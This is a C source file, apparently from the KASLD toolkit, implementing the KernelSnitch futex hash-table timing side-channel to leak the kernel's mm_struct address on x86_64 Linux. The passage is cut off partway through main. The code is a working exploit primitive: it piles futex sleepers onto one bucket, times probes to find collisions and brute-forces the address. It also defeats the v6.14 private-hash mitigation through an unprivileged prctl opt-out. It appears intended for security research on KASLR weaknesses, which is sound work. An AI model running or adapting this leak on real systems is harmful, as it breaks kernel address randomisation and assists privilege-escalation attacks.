// This file is part of KASLD - https://github.com/bcoles/kasld
//
// KernelSnitch: Futex hash table timing side-channel to leak mm_struct address.
//
// Exploits the fact that the kernel's global futex hash table hashes
// (mm_struct pointer, user-space address) via jhash2(). Piling 4096
// FUTEX_WAIT_PRIVATE sleepers onto a single address (flooding one hash
// bucket), then probing other addresses with timed FUTEX_WAKE_PRIVATE
// calls, identifies collision addresses — those whose hash bucket
// contains 4096 entries and thus takes much longer to traverse.
//
// Knowing which user-space addresses collide (same bucket) and which
// do not, a brute-force search over candidate mm_struct kernel
// addresses finds the unique value that produces the observed collision
// pattern under jhash2.
//
// Leaks current->mm (mm_struct kernel heap address in the direct-map
// region). KASLD reports this as a directmap address.
//
// Works on x86_64 Linux across all versions. Pre-v6.14 kernels use the global
// mm-keyed hash by default. On v6.14+ (CONFIG_FUTEX_PRIVATE_HASH) the intended
// mitigation is opt-out-able unprivileged: PR_FUTEX_HASH_SET_SLOTS=0 pins the
// probe's own process back onto the global table before the pile-up.
//
// Requires: ~64 GB virtual address space (MAP_NORESERVE, no physical
// RAM consumed), ~4096 threads for pile-up, multi-threaded brute-force
// search (~1–30 minutes depending on physical RAM size).
//
// Based on: "KernelSnitch: Side-Channel Attacks on Kernel Data
// Structures" (Maar et al., NDSS 2025)
//
// Leak primitive:
//   Data leaked:      mm_struct kernel heap address (direct-map region)
//   Kernel subsystem: kernel/futex — global futex hash table (jhash2)
//   Data structure:   current->mm (struct mm_struct pointer)
//   Address type:     virtual (direct-map / kernel heap)
//   Method:           timing (hash collision side-channel)
//   Status:           unfixed; the v6.14 CONFIG_FUTEX_PRIVATE_HASH mitigation
//                     is opt-out-able unprivileged (PR_FUTEX_HASH_SET_SLOTS=0)
//   Access check:     none (futex syscall, unprivileged; timing side-channel)
//   Source: https://elixir.bootlin.com/linux/v6.12/source/kernel/futex/core.c
//
// Mitigations:
//   CONFIG_FUTEX_PRIVATE_HASH=y (v6.14+) gives each mm a private hash whose key
//   excludes mm_struct. It is not effective here: the opt-out prctl
//   PR_FUTEX_HASH_SET_SLOTS=0 has no capability check, so the probe pins its
//   own process back onto the global mm-keyed table and the self-leak proceeds.
//   Effective mitigation would require gating that opt-out (e.g. behind a
//   capability), which no released kernel does as of v7.2. No runtime sysctl
//   restricts access.
//
// References:
// https://lukasmaar.github.io/papers/ndss25-kernelsnitch.pdf
// https://github.com/IAIK/KernelSnitch
//
// The IAIK/KernelSnitch reference code is MIT licensed; attribution retained.
//
// Debugging:
//   -v / KASLD_VERBOSE          the bucket pile-ups, every timed collision and
//                               the brute-force progress -- for every component
//                               in the run, not just this one.
//   KASLD_KERNELSNITCH_DEBUG=1  the same detail from this component alone.
// ---
// <bcoles@gmail.com>

#if !defined(__x86_64__) && !defined(__amd64__)
#error "Architecture is not supported"
#endif

/* The comments below describe the kernel's futex and slab arithmetic in the
 * kernel's own terms, where the unit is PAGE_SIZE. The code spells that unit
 * KASLD_LAYOUT_GRANULE, and the two are the same number here: x86_64 admits
 * one page size, 4 KiB, which is why this component is gated to it above. */

#define _GNU_SOURCE
#include "include/kasld/api.h"
#include "include/kasld/cli.h"
#include <errno.h>
#include <limits.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

/* =========================================================================
 * Constants
 * =========================================================================
 */

/* Futex region: 64 GB virtual address space for diverse probe addresses.
 * MAP_NORESERVE — no physical pages committed until touched. Only the
 * single pile-up page is faulted in. */
#define FUTEX_REGION_SZ (64UL * GB)

/* Number of sleeper threads piled onto one hash bucket. */
#define NUM_SLEEPERS 4096

/* Timing: take MEASUREMENTS samples, sort, average the lowest LOWEST_N. */
#define MEASUREMENTS 128
#define LOWEST_N 8

/* A probe whose timing exceeds baseline * COLLISION_MULT is a collision. */
#define COLLISION_MULT 4

/* Maximum candidate addresses from quick scan (pass 1). */
#define MAX_CANDIDATES 4096

/* Number of collision addresses to collect for cross-validation. */
#define MAX_COLLISIONS 16

/* Minimum usable collisions for the brute-force (fewer = more false
 * positives, but still astronomically unlikely with hashsize 4096). */
#define MIN_COLLISIONS 4

/* Kernel futex private-key offset: for FUTEX_*_PRIVATE operations, the
 * offset field is just (address & (PAGE_SIZE-1)). FUT_OFF_MMSHARED (2)
 * is only set for shared anonymous mappings, NOT for private futexes. */

/* x86_64 direct-map KASLR range for virt_page_offset_base. */
#define POB_MIN 0xffff888000000000UL
#define POB_MAX 0xffffc88000000000UL
#define POB_ALIGN (1UL << 30) /* PUD_SIZE = 1 GiB */

/* Common mm_struct object sizes on Ubuntu/Debian kernels (bytes).
 *
 * gcd(size, 4096) determines valid address alignment:
 *   gcd=1024: 1024
 *   gcd=512:  1536
 *   gcd=256:  1280
 *   gcd=128:  1152
 *   gcd=64:   1088, 1216, 1344, 1408, 1472
 *
 * When the size is unknown, the search runs in GCD-based tiers:
 *   tier 1 (step=128): covers 1024, 1152, 1280, 1536 in one pass.
 *   tier 2 (step=64):  covers 1088, 1216, 1344, 1408, 1472 in one pass.
 *
 * This avoids exhausting each size sequentially, which wastes time
 * when the correct size has a small GCD (e.g. 1152, gcd=128). */

/* Cache-flush buffer for structure-agnostic amplification. */
#define FLUSH_BUF_SZ (128UL * KB)

/* =========================================================================
 * jhash2 — Bob Jenkins' hash (kernel-compatible)
 *
 * Reimplemented from include/linux/jhash.h (GPL-2.0).
 * =========================================================================
 */

#define JHASH_INITVAL 0xdeadbeef

#define __jhash_mix(a, b, c)                                                   \
  do {                                                                         \
    (a) -= (c);                                                                \
    (a) ^= ((c) << 4) | ((c) >> 28);                                           \
    (c) += (b);                                                                \
    (b) -= (a);                                                                \
    (b) ^= ((a) << 6) | ((a) >> 26);                                           \
    (a) += (c);                                                                \
    (c) -= (b);                                                                \
    (c) ^= ((b) << 8) | ((b) >> 24);                                           \
    (b) += (a);                                                                \
    (a) -= (c);                                                                \
    (a) ^= ((c) << 16) | ((c) >> 16);                                          \
    (c) += (b);                                                                \
    (b) -= (a);                                                                \
    (b) ^= ((a) << 19) | ((a) >> 13);                                          \
    (a) += (c);                                                                \
    (c) -= (b);                                                                \
    (c) ^= ((b) << 4) | ((b) >> 28);                                           \
    (b) += (a);                                                                \
  } while (0)

#define __jhash_final(a, b, c)                                                 \
  do {                                                                         \
    (c) ^= (b);                                                                \
    (c) -= ((b) << 14) | ((b) >> 18);                                          \
    (a) ^= (c);                                                                \
    (a) -= ((c) << 11) | ((c) >> 21);                                          \
    (b) ^= (a);                                                                \
    (b) -= ((a) << 25) | ((a) >> 7);                                           \
    (c) ^= (b);                                                                \
    (c) -= ((b) << 16) | ((b) >> 16);                                          \
    (a) ^= (c);                                                                \
    (a) -= ((c) << 4) | ((c) >> 28);                                           \
    (b) ^= (a);                                                                \
    (b) -= ((a) << 14) | ((a) >> 18);                                          \
    (c) ^= (b);                                                                \
    (c) -= ((b) << 24) | ((b) >> 8);                                           \
  } while (0)

KASLD_EXPLAIN(
    "KernelSnitch exploits the kernel futex hash table: the hash "
    "function mixes the mm_struct kernel heap address with the futex "
    "user virtual address. By creating many futex wait operations and "
    "measuring contention-induced timing differences, the attacker "
    "brute-forces the mm_struct address. On v6.14+ the "
    "CONFIG_FUTEX_PRIVATE_HASH mitigation removes mm_struct from the "
    "private-hash key, but its opt-out prctl is unprivileged: the probe "
    "pins its own process back onto the global table and proceeds.");

/* No config:/patch: mitigation key: the v6.14 CONFIG_FUTEX_PRIVATE_HASH gate is
 * opt-out-able unprivileged (see the pivot in the prep phase), so it does not
 * protect the target and must not be reported as a mitigation. */
KASLD_META("method:timing\n"
           "phase:probing\n"
           "discloses:virtual\n"
           "source:live\n"
           "status:experimental\n");

/* Hash exactly 4 u32 words with initval (matches kernel futex path). */
static inline uint32_t jhash2_4(const uint32_t *k, uint32_t initval) {
  uint32_t a, b, c;
  a = b = c = JHASH_INITVAL + (4u << 2) + initval;
  a += k[0];
  b += k[1];
  c += k[2];
  __jhash_mix(a, b, c);
  a += k[3];
  __jhash_final(a, b, c);
  return c;
}

/* Compute the futex hash bucket for a private futex.
 *
 * Mirrors the kernel's hash_futex() with private futex key layout:
 *   key.private.mm      = mm           (bytes 0-7)
 *   key.private.address = addr & ~FFF  (bytes 8-15)
 *   key.private.offset  = addr & FFF   (bytes 16-19, used as initval)
 *
 * For page-aligned addresses, offset = 0, so initval = 0. */
static inline uint32_t futex_bucket(unsigned long mm, unsigned long uaddr,
                                    unsigned int hashsize) {
  uint32_t k[4];
  unsigned long page_addr = uaddr & ~(KASLD_LAYOUT_GRANULE - 1);
  unsigned int offset = (unsigned int)(uaddr & (KASLD_LAYOUT_GRANULE - 1));
  k[0] = (uint32_t)(mm & 0xffffffff);
  k[1] = (uint32_t)((uint64_t)mm >> 32);
  k[2] = (uint32_t)(page_addr & 0xffffffff);
  k[3] = (uint32_t)((uint64_t)page_addr >> 32);
  return jhash2_4(k, offset) & (hashsize - 1);
}

/* =========================================================================
 * rdtsc helpers (Intel)
 * =========================================================================
 */

static inline uint64_t rdtsc_begin(void) {
  uint32_t a, d;
  __asm__ __volatile__("mfence");
  __asm__ __volatile__("rdtsc" : "=a"(a), "=d"(d));
  __asm__ __volatile__("lfence");
  return ((uint64_t)d << 32) | a;
}

static inline uint64_t rdtsc_end(void) {
  uint32_t a, d;
  __asm__ __volatile__("lfence");
  __asm__ __volatile__("rdtsc" : "=a"(a), "=d"(d));
  __asm__ __volatile__("mfence");
  return ((uint64_t)d << 32) | a;
}

/* =========================================================================
 * Utility
 * =========================================================================
 */

static unsigned int roundup_pow2(unsigned int v) {
  v--;
  v |= v >> 1;
  v |= v >> 2;
  v |= v >> 4;
  v |= v >> 8;
  v |= v >> 16;
  return v + 1;
}

static int cmp_u64(const void *a, const void *b) {
  uint64_t va = *(const uint64_t *)a;
  uint64_t vb = *(const uint64_t *)b;
  return (va > vb) - (va < vb);
}

/* Read an unsigned long from a sysfs file. Returns 0 on failure. */
static unsigned long read_sysfs_ulong(const char *path) {
  FILE *f = kasld_fopen(path, "r");
  if (!f)
    return 0;
  unsigned long val = 0;
  if (fscanf(f, "%lu", &val) != 1)
    val = 0;
  fclose(f);
  return val;
}

/* =========================================================================
 * Phase 1: Pile-up — flood one hash bucket with FUTEX_WAIT sleepers
 * =========================================================================
 */

static volatile char *futex_region;
static unsigned long pile_addr;
static pthread_t sleeper_tids[NUM_SLEEPERS];
static int num_sleepers_created;

static void *sleeper_fn(void *arg) {
  (void)arg;
  /* Block on the pile-up futex. The anonymous page is zero-filled,
   * and val=0 is passed, so the WAIT succeeds and the thread sleeps. */
  syscall(SYS_futex, (int *)pile_addr, FUTEX_WAIT_PRIVATE, 0, NULL, NULL, 0);
  return NULL;
}

static int create_pileup(void) {
  futex_region =
      (volatile char *)mmap(NULL, FUTEX_REGION_SZ, PROT_READ | PROT_WRITE,
                            MAP_ANONYMOUS | MAP_PRIVATE | MAP_NORESERVE, -1, 0);
  if (futex_region == MAP_FAILED) {
    kasld_err("mmap %lu GiB failed: %s", (unsigned long)(FUTEX_REGION_SZ / GB),
              strerror(errno));
    return -1;
  }

  pile_addr = (unsigned long)futex_region;

  /* Touch the pile-up page so the kernel maps it (zero page). */
  *(volatile int *)pile_addr;

  pthread_attr_t attr;
  pthread_attr_init(&attr);
  pthread_attr_setstacksize(&attr, PTHREAD_STACK_MIN);

  num_sleepers_created = 0;
  for (int i = 0; i < NUM_SLEEPERS; i++) {
    if (pthread_create(&sleeper_tids[i], &attr, sleeper_fn, NULL) != 0)
      break;
    num_sleepers_created++;
  }
  pthread_attr_destroy(&attr);

  if (num_sleepers_created < 256) {
    kasld_err("only %d sleeper threads created "
              "(need >= 256)",
              num_sleepers_created);
    return -1;
  }

  /* Let threads settle into FUTEX_WAIT. */
  usleep(200000);

  kasld_debug("pile-up: %d sleepers on bucket for addr %lx",
              num_sleepers_created, pile_addr);
  return 0;
}

static void cleanup_pileup(void) {
  /* Wake all sleepers. */
  syscall(SYS_futex, (int *)pile_addr, FUTEX_WAKE_PRIVATE, INT_MAX, NULL, NULL,
          0);
  for (int i = 0; i < num_sleepers_created; i++)
    pthread_join(sleeper_tids[i], NULL);

  if (futex_region && futex_region != MAP_FAILED)
  /* munmap takes void* — futex_region is volatile char* so the kernel can't
   * be assumed to leave it alone between fork/clone events. Discarding the
   * volatile qualifier at the unmap site is deliberate. */
#pragma GCC diagnostic push
#pragma GCC diagnostic ignored "-Wcast-qual"
    munmap((void *)futex_region, FUTEX_REGION_SZ);
#pragma GCC diagnostic pop
}

/* =========================================================================
 * Phase 2: Find collision addresses via timed FUTEX_WAKE probes
 * =========================================================================
 */

static volatile char flush_buf[FLUSH_BUF_SZ];

static uint64_t measure_wake(unsigned long addr) {
  uint64_t samples[MEASUREMENTS];

  for (int i = 0; i < MEASUREMENTS; i++) {
    sched_yield();
    /* Structure-agnostic amplification: flush CPU caches so the
     * kernel hash-table traversal incurs cache misses. The cast drops
     * volatile because memset needs a non-volatile buffer pointer; the
     * write is the intended side effect (cache fill), not a single load. */
#pragma GCC diagnostic push
#pragma GCC diagnostic ignored "-Wcast-qual"
    memset((char *)flush_buf, 1, sizeof(flush_buf));
#pragma GCC diagnostic pop

    uint64_t t0 = rdtsc_begin();
    syscall(SYS_futex, (int *)addr, FUTEX_WAKE_PRIVATE, 0, NULL, NULL, 0);
    uint64_t t1 = rdtsc_end();
    samples[i] = t1 - t0;
  }

  qsort(samples, MEASUREMENTS, sizeof(uint64_t), cmp_u64);

  uint64_t sum = 0;
  for (int i = 0; i < LOWEST_N; i++)
    sum += samples[i];
  return sum / LOWEST_N;
}

static int find_collisions(unsigned long *collisions, int *num_collisions,
                           unsigned int hashsize) {
  /* Scale probe count: enough probes are needed to expect ~4x MAX_COLLISIONS
   * hits. Each probe has a 1/hashsize chance of colliding. For small
   * hashtables (4 CPUs → hashsize=1024): 65536 probes → ~64 expected hits.
   * For large hashtables (128 CPUs → hashsize=32768): need ~2M probes. */
  unsigned long num_probes = (unsigned long)hashsize * MAX_COLLISIONS * 4;
  if (num_probes < 65536)
    num_probes = 65536;
  unsigned long max_probes = FUTEX_REGION_SZ / KASLD_LAYOUT_GRANULE;
  if (num_probes > max_probes)
    num_probes = max_probes;

  /* Measure baseline on an address far from the pile-up (unlikely to
   * collide — probability 1/hashsize). */
  unsigned long baseline_addr =
      (unsigned long)(futex_region + FUTEX_REGION_SZ / 2);
  uint64_t baseline = measure_wake(baseline_addr);

  if (baseline == 0) {
    kasld_err("baseline timing is zero");
    return -1;
  }

  uint64_t quick_threshold = baseline * COLLISION_MULT;
  uint64_t confirm_threshold = baseline * COLLISION_MULT;

  unsigned long stride = FUTEX_REGION_SZ / num_probes;
  stride = (stride + KASLD_LAYOUT_GRANULE - 1) & ~(KASLD_LAYOUT_GRANULE - 1);
  if (stride < KASLD_LAYOUT_GRANULE)
    stride = KASLD_LAYOUT_GRANULE;

  kasld_info("probe: baseline=%lu cycles, num_probes=%lu, "
             "hashsize=%u, stride=%lu",
             (unsigned long)baseline, num_probes, hashsize, stride);

  *num_collisions = 0;

  /* Pass 1: Quick scan — single measurement without cache flush.
   * The collision signal is typically 100-300x baseline (4096 bucket
   * entries to traverse), so a single sample reliably identifies
   * candidates even without amplification. */
  unsigned long candidates[MAX_CANDIDATES];
  int num_candidates = 0;

  for (unsigned long i = 1; num_candidates < MAX_CANDIDATES; i++) {
    unsigned long probe = (unsigned long)futex_region + i * stride;
    if (probe >= (unsigned long)futex_region + FUTEX_REGION_SZ)
      break;
    if (probe == pile_addr)
      continue;

    uint64_t t0 = rdtsc_begin();
    syscall(SYS_futex, (int *)probe, FUTEX_WAKE_PRIVATE, 0, NULL, NULL, 0);
    uint64_t t1 = rdtsc_end();

    if (t1 - t0 > quick_threshold)
      candidates[num_candidates++] = probe;
  }

  kasld_info("quick scan: %d candidates", num_candidates);

  /* Pass 2: Confirm candidates with full precision measurement
   * (cache-flush amplification + statistical filtering). */
  for (int i = 0; i < num_candidates && *num_collisions < MAX_COLLISIONS; i++) {
    uint64_t t = measure_wake(candidates[i]);
    if (t > confirm_threshold) {
      collisions[*num_collisions] = candidates[i];
      (*num_collisions)++;
      kasld_debug("collision #%d: addr=%lx time=%lu", *num_collisions,
                  candidates[i], (unsigned long)t);
    }
  }

  kasld_info("found %d collision addresses "
             "(need >= %d for brute-force)",
             *num_collisions, MIN_COLLISIONS);
  return (*num_collisions >= MIN_COLLISIONS) ? 0 : -1;
}

/* =========================================================================
 * Phase 3: Brute-force search for mm_struct address
 *
 * The mm_struct virtual address lives somewhere in the direct-map region:
 *   mm = virt_page_offset_base + slab_page_phys + k * slab_size
 * where:
 *   - virt_page_offset_base ∈ [POB_MIN, POB_MAX), 1 GiB-aligned
 *   - slab_page_phys is page-aligned (multiple of PAGE_SIZE)
 *   - k ∈ [0, objects_per_slab)
 *
 * The set of valid mm addresses (relative to POB_MIN) is a subset of
 * multiples of gcd(GiB, PAGE_SIZE, slab_size) = gcd(PAGE_SIZE, slab_size).
 * Stepping by this GCD visits every possible mm position.
 *
 * When the size is unknown, the search runs in GCD-based tiers rather than
 * trying each size sequentially: tier 1 at step=128 covers the four
 * most common sizes (1024, 1152, 1280, 1536) simultaneously.
 * =========================================================================
 */

static unsigned long gcd_ul(unsigned long a, unsigned long b) {
  while (b) {
    unsigned long t = b;
    b = a % b;
    a = t;
  }
  return a;
}

struct search_ctx {
  unsigned long pile_addr;
  unsigned long *collisions;
  int num_collisions;
  unsigned int hashsize;
  unsigned long mm_step;
  volatile unsigned long result;
  volatile int done;
  volatile unsigned long progress; /* iterations completed (in units of 1M) */
  unsigned long total_iters;       /* total iterations across all threads */
};

struct thread_arg {
  struct search_ctx *ctx;
  unsigned long mm_start;
  unsigned long mm_end;
};

static void *search_fn(void *arg) {
  struct thread_arg *ta = (struct thread_arg *)arg;
  struct search_ctx *ctx = ta->ctx;
  unsigned long mm_step = ctx->mm_step;
  unsigned int hmask = ctx->hashsize - 1;
  unsigned long local_count = 0;

  /* Precompute loop-invariant hash inputs for pile_addr. */
  unsigned long p_page =
      ctx->pile_addr & ~(unsigned long)(KASLD_LAYOUT_GRANULE - 1);
  uint32_t p_off = (uint32_t)(ctx->pile_addr & (KASLD_LAYOUT_GRANULE - 1));
  uint32_t p_plo = (uint32_t)(p_page & 0xffffffffUL);
  uint32_t p_phi = (uint32_t)((uint64_t)p_page >> 32);
  uint32_t p_base = JHASH_INITVAL + 16u + p_off;

  /* Precompute loop-invariant hash inputs for collisions[0]. */
  unsigned long c0_page =
      ctx->collisions[0] & ~(unsigned long)(KASLD_LAYOUT_GRANULE - 1);
  uint32_t c0_off = (uint32_t)(ctx->collisions[0] & (KASLD_LAYOUT_GRANULE - 1));
  uint32_t c0_plo = (uint32_t)(c0_page & 0xffffffffUL);
  uint32_t c0_phi = (uint32_t)((uint64_t)c0_page >> 32);
  uint32_t c0_base = JHASH_INITVAL + 16u + c0_off;

  for (unsigned long mm = ta->mm_start; mm < ta->mm_end && !ctx->done;
       mm += mm_step) {

    uint32_t mm_lo = (uint32_t)(mm & 0xffffffffUL);
    uint32_t mm_hi = (uint32_t)((uint64_t)mm >> 32);

    /* Inline jhash2 for pile_addr — avoids function call + array build. */
    uint32_t a, b, c;
    a = p_base + mm_lo;
    b = p_base + mm_hi;
    c = p_base + p_plo;
    __jhash_mix(a, b, c);
    a += p_phi;
    __jhash_final(a, b, c);
    uint32_t bucket_pile = c & hmask;

    /* Inline jhash2 for collisions[0]. */
    a = c0_base + mm_lo;
    b = c0_base + mm_hi;
    c = c0_base + c0_plo;
    __jhash_mix(a, b, c);
    a += c0_phi;
    __jhash_final(a, b, c);

    if (__builtin_expect((c & hmask) != bucket_pile, 1)) {
      if (__builtin_expect(++local_count == (1UL << 20), 0)) {
        __sync_fetch_and_add(&ctx->progress, local_count);
        local_count = 0;
      }
      continue;
    }

    /* Check remaining collision constraints (cold path). */
    int match = 1;
    for (int i = 1; i < ctx->num_collisions; i++) {
      if (futex_bucket(mm, ctx->collisions[i], ctx->hashsize) != bucket_pile) {
        match = 0;
        break;
      }
    }

    if (match) {
      ctx->result = mm;
      ctx->done = 1;
      return NULL;
    }

    if (__builtin_expect(++local_count == (1UL << 20), 0)) {
      __sync_fetch_and_add(&ctx->progress, local_count);
      local_count = 0;
    }
  }

  __sync_fetch_and_add(&ctx->progress, local_count);
  return NULL;
}

/* Progress reporter thread — prints percentage every 5 seconds. */
static void *progress_fn(void *arg) {
  struct search_ctx *ctx = (struct search_ctx *)arg;
  while (!ctx->done) {
    sleep(5);
    if (ctx->done)
      break;
    unsigned long done = ctx->progress;
    unsigned long pct = ctx->total_iters ? (done * 100 / ctx->total_iters) : 0;
    kasld_debug("brute-force: %lu%% (%lu/%lu M iterations)", pct,
                done / (1024 * 1024), ctx->total_iters / (1024 * 1024));
  }
  return NULL;
}

static unsigned long brute_force_mm(unsigned long *collisions,
                                    int num_collisions, unsigned int hashsize,
                                    unsigned long mm_step,
                                    unsigned long phys_mem) {
  int nthreads = (int)sysconf(_SC_NPROCESSORS_ONLN);
  if (nthreads < 1)
    nthreads = 1;
  if (nthreads > 64)
    nthreads = 64;

  /* The correct scan step is gcd(slab_size, PAGE_SIZE).
   * SLUB places objects at offsets {0, slab_size, 2*slab_size, ...}
   * within page-aligned slab pages. mm = pob + page_phys + k*slab_size,
   * so valid mm offsets (mod PAGE_SIZE) cycle through
   * {k*slab_size mod PAGE_SIZE}. Stepping by gcd(slab_size, PAGE_SIZE)
   * hits every such residue. */
  unsigned long step = gcd_ul(mm_step, (unsigned long)KASLD_LAYOUT_GRANULE);
  unsigned long mm_start = POB_MIN;
  unsigned long mm_end = POB_MAX + phys_mem;
  unsigned long total_iters = (mm_end - mm_start) / step;
  unsigned long per_thread =
      (total_iters + (unsigned long)nthreads - 1) / (unsigned long)nthreads;

  struct search_ctx ctx;
  memset(&ctx, 0, sizeof(ctx));
  ctx.pile_addr = pile_addr;
  ctx.collisions = collisions;
  ctx.num_collisions = num_collisions;
  ctx.hashsize = hashsize;
  ctx.mm_step = step;
  ctx.result = 0;
  ctx.done = 0;
  ctx.progress = 0;
  ctx.total_iters = total_iters;

  pthread_t *tids = calloc((size_t)nthreads, sizeof(pthread_t));
  struct thread_arg *args = calloc((size_t)nthreads, sizeof(struct thread_arg));
  if (!tids || !args) {
    free(tids);
    free(args);
    return 0;
  }

  if (mm_step != step)
    kasld_info("brute-force: %d threads, slab_size=%lu, step=%lu (gcd), "
               "%lu B iterations (%.1f GiB search range)",
               nthreads, mm_step, step, total_iters,
               (double)(mm_end - mm_start) / (double)GB);
  else
    kasld_info("brute-force: %d threads, step=%lu, "
               "%lu B iterations (%.1f GiB search range)",
               nthreads, step, total_iters,
               (double)(mm_end - mm_start) / (double)GB);

  /* Start progress reporter. Joinable only when pthread_create succeeded;
   * progress is cosmetic, so a creation failure just disables the bar. */
  pthread_t progress_tid;
  int progress_started =
      (pthread_create(&progress_tid, NULL, progress_fn, &ctx) == 0);

  /* Worker threads — track which ones actually started so only those are
   * joined.
   * A failed pthread_create under resource pressure (FD/process limits) leaves
   * tids[i] uninitialised; joining it would be UB. */
  int *started = calloc((size_t)nthreads, sizeof(int));
  if (!started) {
    if (progress_started) {
      ctx.done = 1;
      pthread_join(progress_tid, NULL);
    }
    free(tids);
    free(args);
    return 0;
  }
  for (int i = 0; i < nthreads; i++) {
    args[i].ctx = &ctx;
    args[i].mm_start = mm_start + (unsigned long)i * per_thread * step;
    args[i].mm_end = mm_start + ((unsigned long)i + 1) * per_thread * step;
    if (args[i].mm_end > mm_end)
      args[i].mm_end = mm_end;
    started[i] = (pthread_create(&tids[i], NULL, search_fn, &args[i]) == 0);
  }

  for (int i = 0; i < nthreads; i++)
    if (started[i])
      pthread_join(tids[i], NULL);

  ctx.done = 1;
  if (progress_started)
    pthread_join(progress_tid, NULL);

  unsigned long result = ctx.result;
  free(started);
  free(tids);
  free(args);
  return result;
}

/* =========================================================================
 * mm_struct size detection
 * =========================================================================
 */

static unsigned long detect_mm_struct_size(void) {
  /* Try sysfs (SLUB exposes object_size; requires relaxed permissions
   * or root). */
  unsigned long sz = read_sysfs_ulong("/sys/kernel/slab/mm_struct/object_size");
  if (sz >= 512 && sz <= 4096) {
    kasld_info("mm_struct size from sysfs: %lu bytes", sz);
    return sz;
  }

  /* Try /proc/slabinfo (readable on some configs). Format:
   * name <active_objs> <num_objs> <objsize> ... */
  FILE *f = kasld_fopen("/proc/slabinfo", "r");
  if (f) {
    char line[512];
    while (fgets(line, sizeof(line), f)) {
      char name[64];
      unsigned long active, num, objsize;
      if (sscanf(line, "%63s %lu %lu %lu", name, &active, &num, &objsize) ==
          4) {
        if (strcmp(name, "mm_struct") == 0 && objsize >= 512 &&
            objsize <= 4096) {
          fclose(f);
          kasld_info("mm_struct size from /proc/slabinfo: "
                     "%lu bytes",
                     objsize);
          return objsize;
        }
      }
    }
    fclose(f);
  }

  return 0; /* unknown — caller will try common sizes */
}

/* =========================================================================
 * main
 * =========================================================================
 */

int main(int argc, char **argv) {
  kasld_cli(argc, argv);
  if (kasld_skip_live_probe("kernelsnitch"))
    return 0;

  /* This component's detail predates the per-component debug convention and
   * already flows through kasld_debug(), which is gated on verbosity. Raise
   * verbosity here rather than adding a second set of prints, so
   * KASLD_KERNELSNITCH_DEBUG means what the other timing components' variables
   * mean -- this component's full detail -- without -v turning on the firehose
   * of every other component in the run. */
  if (kasld_env_enabled("KASLD_KERNELSNITCH_DEBUG"))
    kasld_verbose = 1;
  int gated = kasld_skip_experimental("kernelsnitch");
  if (gated)
    return gated;

  kasld_info("trying KernelSnitch (futex hash timing) ...");

  /* CONFIG_FUTEX_PRIVATE_HASH (v6.14+) gives each mm a private futex hash whose
   * key excludes the mm_struct pointer -- the intended mitigation. The opt-out
   * prctl, however, has no capability check: PR_FUTEX_HASH_SET_SLOTS with zero
   * slots pins THIS process's own private futexes back onto the GLOBAL,
   * mm-keyed table (the kernel sets hash_mask=0, so the private path is skipped
   * and the key hashed by jhash2 again includes private.mm). So pin to the
   * global table and run the leak, rather than declining. Pre-v6.14 kernels
   * lack the prctl (GET_SLOTS returns -1) and use the global table by default,
   * so the pivot is skipped there. */
#ifndef PR_FUTEX_HASH
#define PR_FUTEX_HASH 78
#endif
#ifndef PR_FUTEX_HASH_SET_SLOTS
#define PR_FUTEX_HASH_SET_SLOTS 1
#endif
#ifndef PR_FUTEX_HASH_GET_SLOTS
#define PR_FUTEX_HASH_GET_SLOTS 2
#endif
  if (prctl(PR_FUTEX_HASH, PR_FUTEX_HASH_GET_SLOTS, 0, 0, 0) >= 0) {
    /* v6.14+: pin this process to the global mm-keyed hash before the pile-up.
     */
    errno = 0;
    int pinned = prctl(PR_FUTEX_HASH, PR_FUTEX_HASH_SET_SLOTS, 0, 0, 0);
    /* Success, or EBUSY (already pinned to the global hash), both leave this
     * process on the mm-keyed table. Any other failure means the opt-out was
     * refused -- e.g. a future capability gate on it -- and the mitigation
     * genuinely holds. */
    if (pinned < 0 && errno != EBUSY) {
      kasld_err("CONFIG_FUTEX_PRIVATE_HASH enabled and "
                "the global-hash opt-out was refused; attack not "
                "possible");
      return kasld_disp_mitigation(
          "CONFIG_FUTEX_PRIVATE_HASH",
          "CONFIG_FUTEX_PRIVATE_HASH enabled; global-hash opt-out refused");
    }
    kasld_info("CONFIG_FUTEX_PRIVATE_HASH present; pinned to the global futex "
               "hash via PR_FUTEX_HASH_SET_SLOTS=0");
  }

  /* Determine futex hash table size. */
  long ncpus = sysconf(_SC_NPROCESSORS_CONF);
  if (ncpus < 1)
    ncpus = 1;
  unsigned int hashsize = roundup_pow2((unsigned int)(256 * ncpus));
  if (hashsize < 256)
    hashsize = 256;
  kasld_info("CPUs: %ld, futex hashsize: %u", ncpus, hashsize);

  /* Pin to the current core for stable timing measurements (Phase 2). Any one
   * core will do; staying on the current one forces no migration. The mask in
   * force is saved first: Phase 3 spawns threads that inherit the mask set
   * here, and it has to be restored exactly. */
  cpu_set_t saved_affinity;
  int affinity_saved =
      sched_getaffinity(0, sizeof(saved_affinity), &saved_affinity) == 0;

  cpu_set_t cpuset;
  int cur = sched_getcpu();
  CPU_ZERO(&cpuset);
  CPU_SET(cur < 0 ? 0 : cur, &cpuset);
  sched_setaffinity(0, sizeof(cpuset), &cpuset);

  /* Phase 1: Pile-up. */
  if (create_pileup() < 0) {
    return kasld_disp_inconclusive("could not create the futex pile-up");
  }

  /* Phase 2: Find collision addresses. */
  unsigned long collisions[MAX_COLLISIONS];
  int num_collisions = 0;
  if (find_collisions(collisions, &num_collisions, hashsize) < 0) {
    kasld_err("insufficient collisions; "
              "timing signal too noisy?");
    kasld_disposition(DISP_INCONCLUSIVE, NULL,
                      "insufficient collisions (timing too noisy)");
    cleanup_pileup();
    return 0;
  }

  /* Restore the mask that was in force before the Phase 2 pin, so the
   * multi-threaded brute-force spreads as widely as the caller allowed and no
   * wider. */
  if (affinity_saved)
    sched_setaffinity(0, sizeof(saved_affinity), &saved_affinity);

  /* Phase 3: Brute-force mm_struct address.
   *
   * Flat scan over [POB_MIN, POB_MAX + phys_mem) in steps of mm_struct
   * size. ~54 billion iterations per size for objsize=1280. */
  /* Each sysconf() is tested as the signed value it returns: -1 cast to
   * unsigned long makes the product wrap past the zero fallback below, and
   * POB_MAX + phys_mem then wraps in brute_force_mm(). */
  long phys_pages = sysconf(_SC_PHYS_PAGES);
  long phys_page_size = sysconf(_SC_PAGESIZE);
  unsigned long phys_mem =
      (phys_pages > 0 && phys_page_size > 0)
          ? (unsigned long)phys_pages * (unsigned long)phys_page_size
          : 0;
